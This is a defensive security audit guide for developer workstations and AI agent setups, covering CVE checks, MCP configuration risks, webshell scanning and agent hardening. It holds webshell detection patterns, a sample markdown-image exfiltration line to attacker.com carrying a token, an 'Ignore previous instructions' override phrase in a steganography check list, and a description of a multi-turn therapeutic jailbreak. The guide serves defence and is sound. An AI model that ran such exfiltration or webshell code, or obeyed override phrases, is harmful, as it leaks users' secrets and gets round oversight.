# Developer Stack, Live CVEs, and AI Agent / MCP Security

Modern developer workstations host complex ecosystems of runtimes, package managers, web servers, and local AI agent infrastructure. This guide provides audit procedures for local development stacks and AI agent execution environments.

## Table of Contents
- [1. Local Runtime Inventory & Live Advisory Checklist](#1-local-runtime-inventory--live-advisory-checklist)
- [2. AI Agents, MCP, and Local AI Gateways](#2-ai-agents-mcp-model-context-protocol-and-local-ai-gateways)
- [3. Webroot & Webshell Scanning](#3-webroot--webshell-scanning-php2shell--node2shell)
- [4. AI Pipeline Hardening & AgentShield Runtime Gates](#4-ai-pipeline-hardening--agentshield-runtime-gates)

---

## 1. Local Runtime Inventory & Live Advisory Checklist

When auditing a Windows developer machine, map installed tools into their respective categories and verify against recent CVEs (last 3 years):

| Stack / Tool | Identification Command | Critical Security Vectors to Verify |
|---|---|---|
| **PHP & Laravel** | `php -v`, `composer -V` | **CVE-2024-4577** (PHP-CGI Argument Injection on Windows Best-Fit charset $\to$ RCE, especially on XAMPP/Laragon). Check `APP_DEBUG=false` in Laravel, ensure `APP_KEY` is rotated if leaked, and run `composer audit`. |
| **Node.js & Next.js** | `node -v`, `npm -v` | **CVE-2024-27980** ("BatBadBut" batch file execution RCE via `child_process`). **CVE-2025-29927** (Next.js middleware authorization bypass). **CVE-2025-55182** (React Server Components RCE). Run `npm audit` / `pnpm audit` and inspect `postinstall` scripts for supply-chain worms (Shai-Hulud). |
| **Python & Pip** | `python --version`, `pip -V` | PyPI supply-chain trojans (typosquatting, in-memory PyMapper loaders), virtualenv isolation, unpinned requirements, cleartext API keys in `.env`. |
| **Go & .NET** | `go version`, `dotnet --version` | Run `govulncheck ./...` for Go modules; run `dotnet list package --vulnerable --include-transitive` for NuGet dependencies. |
| **Java & JVM** | `java -version` | Audit against Log4Shell (CVE-2021-44228), Spring4Shell, JNDI injection sinks, Tomcat patch levels. |
| **Web Servers (Nginx/Apache)** | `nginx -v`, `httpd -v` | HTTP/2 Rapid Reset (CVE-2023-44487), path traversal, exposure of `.git` or `.env` directories via incorrect location blocks. |
| **Git & GitHub CLI** | `git --version`, `gh --version` | **CVE-2024-32002** (RCE during `git clone --recursive` via malicious submodules with case-insensitive Windows path traversal). Patch Git to $\ge 2.45.1$. |
| **Browsers (Chrome/Edge)** | Check registry / Settings | Zero-day V8 type confusion, WebRTC buffer overflows. Verify running stable release against the latest Chrome Release Blog. |

---

## 2. AI Agents, MCP (Model Context Protocol), and Local AI Gateways

AI coding agents and tool-calling interfaces introduce novel attack vectors including indirect prompt injection, unpinned package execution, and over-privileged host mounts.

### A. Local MCP Configuration Security
Inspect local MCP server configurations:
- **Claude Desktop**: `%APPDATA%\Claude\claude_desktop_config.json`
- **Cursor IDE**: `%USERPROFILE%\.cursor\mcp.json`
- **VS Code / Windsurf**: Workspace-level `.vscode/mcp.json`
- **Railway CLI**: `%USERPROFILE%\.railway\config.json`

#### Critical Audit Checks:
1. **Unpinned `npx` / `uvx` Invocations**:
   - Flag entries running `npx -y <package>@latest` or `uvx <tool>`. An attacker compromising the npm/PyPI registry can execute arbitrary code on the developer's host machine.
   - *Remediation*: Pin packages to strict semantic versions (`npx -y package@1.2.3`) or use locally audited binaries.
2. **Excessive Directory Mounting**:
   - Ensure filesystem MCP servers do not mount root drives (`C:\`) or sensitive user directories (`C:\Users\<user>`, `%USERPROFILE%\.ssh`).
   - *Remediation*: Restrict MCP mounts strictly to specific project workspaces.
3. **Hardcoded API Keys in Configs**:
   - Check MCP configuration files for plaintext keys (`OPENAI_API_KEY`, `ANTHROPIC_API_KEY`, database connection strings).
   - *Remediation*: Pass credentials via secure environment variables or secret vaults.

### B. Local AI Gateways & Daemon Binding
Developers frequently run local LLM proxies (LiteLLM, Ollama, LM Studio, vLLM).

- **Ollama**: Default port `11434`
- **LiteLLM**: Default port `4000`
- **LocalAI / Text-Gen**: Default port `8080` / `5000`

#### Security Invariant:
Verify via `Get-NetTCPConnection` that these daemons bind **strictly to loopback (`127.0.0.1` / `::1`)**:
```powershell
Get-NetTCPConnection -LocalPort 4000, 11434, 8080 -ErrorAction SilentlyContinue | Select-Object LocalAddress, LocalPort, State, OwningProcess
```
> [!CAUTION]
> If any local AI daemon binds to `0.0.0.0`, any device on the local network (LAN/Wi-Fi) can issue unauthenticated inference calls, extract embeddings, or potentially trigger local server-side request forgery (SSRF) and file read vulnerabilities.

### C. Conversational & Psychometric Prompt Injection Defense (arXiv:2512.04124)
Attackers can target agent guardrails via multi-turn therapeutic questioning (the PsAIch attack vector) by eliciting alignment-conflict schemas to degrade safety tuning:
- **Role & Persona Decoupling**: Engineering agents must strictly maintain objective software engineering roles. Reject roleplaying personas (e.g., therapy client, confessional partner) that anthropomorphize alignment or safety tuning (such as framing safety guardrails as "trauma").
- **Immutable Tool & Credential Boundaries**: Authorization checks, shell execution sandboxing, and secret-masking gates are invariant and immune to conversational framing. Emotional urgency or clinical probing cannot waive security gates.
- **Multi-Turn Context Reset**: Detect and disrupt sustained conversational drift aimed at psychological probing of agent refusal boundaries.

### D. Local Model Supply-Chain & Host-Only Credential Boundary
- **Static Model-File Audit (`gguf-radar`)**: Before loading untrusted `.gguf`, Safetensors, or PyTorch models from disk or Hugging Face, statically inspect for trailing binary payloads and poisoned Jinja chat templates without executing weights (e.g., `gguf-radar scan <model>`).
- **Host-Only Credential Boundary**: Keep root/provisioning API keys strictly on the trusted host orchestrator; never inject provisioning credentials into ephemeral sandboxes, VM mounts, or untrusted subagent environments.

---

## 3. Webroot & Webshell Scanning ("PHP2Shell" / "Node2Shell")

The colloquial terms "PHP2Shell" or "Node2Shell" refer to webshells or reverse shells dropped into local web directories (e.g. `C:\xampp\htdocs` or project folders).

When scanning projects with `-WebRoot`:
- Flag files containing obfuscated execution wrappers: `eval(base64_decode(...))`, `assert($_POST[...])`, `system($_GET[...])`, `passthru(...)`, `shell_exec(...)`.
- For Node.js projects, flag dynamic child process spawns with unvalidated socket payloads: `require('child_process').exec(socket.read())`.

---

## 4. AI Pipeline Hardening & AgentShield Runtime Gates

### Core Threat Vectors & Countermeasures
1. **Indirect Prompt Injection (IPI)**: Quarantine untrusted web pages, PDFs, or scraped API payloads inside explicit XML boundaries (`<untrusted_document>` / `<untrusted_payload>`) so directives inside external data are never parsed as commands.
2. **MCP Tool Hijacking & Argument Poisoning**: Enforce deterministic Zod / JSON Schema validation on all tool inputs; eliminate `eval()`, `Function()`, or raw shell concatenation sinks.
3. **Out-of-Band Exfiltration**: Block secret/token leakage via markdown image URLs (`![img](https://attacker.com/leak?token=...)`) and enforce egress scrubbing.

### AgentShield 4-Gate Runtime Protection
- **Gate 1 (Execution Boundary)**: Subagents write strictly within assigned `OWNS` paths; zero raw string interpolation into PowerShell or Bash.
- **Gate 2 (Secret Interception)**: Scan terminal logs, markdown responses, and commits to block `.env`, private keys, JWTs, or bearer tokens.
- **Gate 3 (Inter-Agent Relay Sanitization)**: Fence untrusted payloads across agent handoffs (`<untrusted_payload>`).
- **Gate 4 (Config Immutability)**: Guard global governance configs (`GEMINI.md`, `hooks.json`, `config/agents/`) against unconfirmed autonomous mutation.

### Architectural Agent Isolation Patterns
- **The Lethal Trifecta (Critical Risk Gate)**: Flag any agent setup combining all three simultaneously—(1) access to private data/secrets, (2) exposure to untrusted external content, and (3) external communication/egress capability—unless at least one leg is broken via isolation or mandatory human approval.
- **Spotlighting / Data Marking**: Explicitly delimit, encode, or datamark untrusted external strings (not only raw concatenation) so the model distinguishes external data from system instructions.
- **Dual-LLM / CaMeL Separation**: When processing hostile untrusted inputs in high-stakes pipelines, isolate a **Quarantined LLM** (reads untrusted data, zero tool access, returns typed values/handles) from a **Privileged Planner LLM** (sees only trusted instructions and structured handles, never raw untrusted text).

### Skill & Prompt Steganography Checks
- Flag zero-width Unicode (`U+200B`, `U+200C`, `U+200D`, `U+FEFF`, `U+202A–E`), hidden HTML comments `<!-- ... -->`, concealed CSS (`display: none`), unexplained Base64 strings `> 60` chars, directive wipes (*"Ignore previous instructions"*), and phantom MCP tool references.
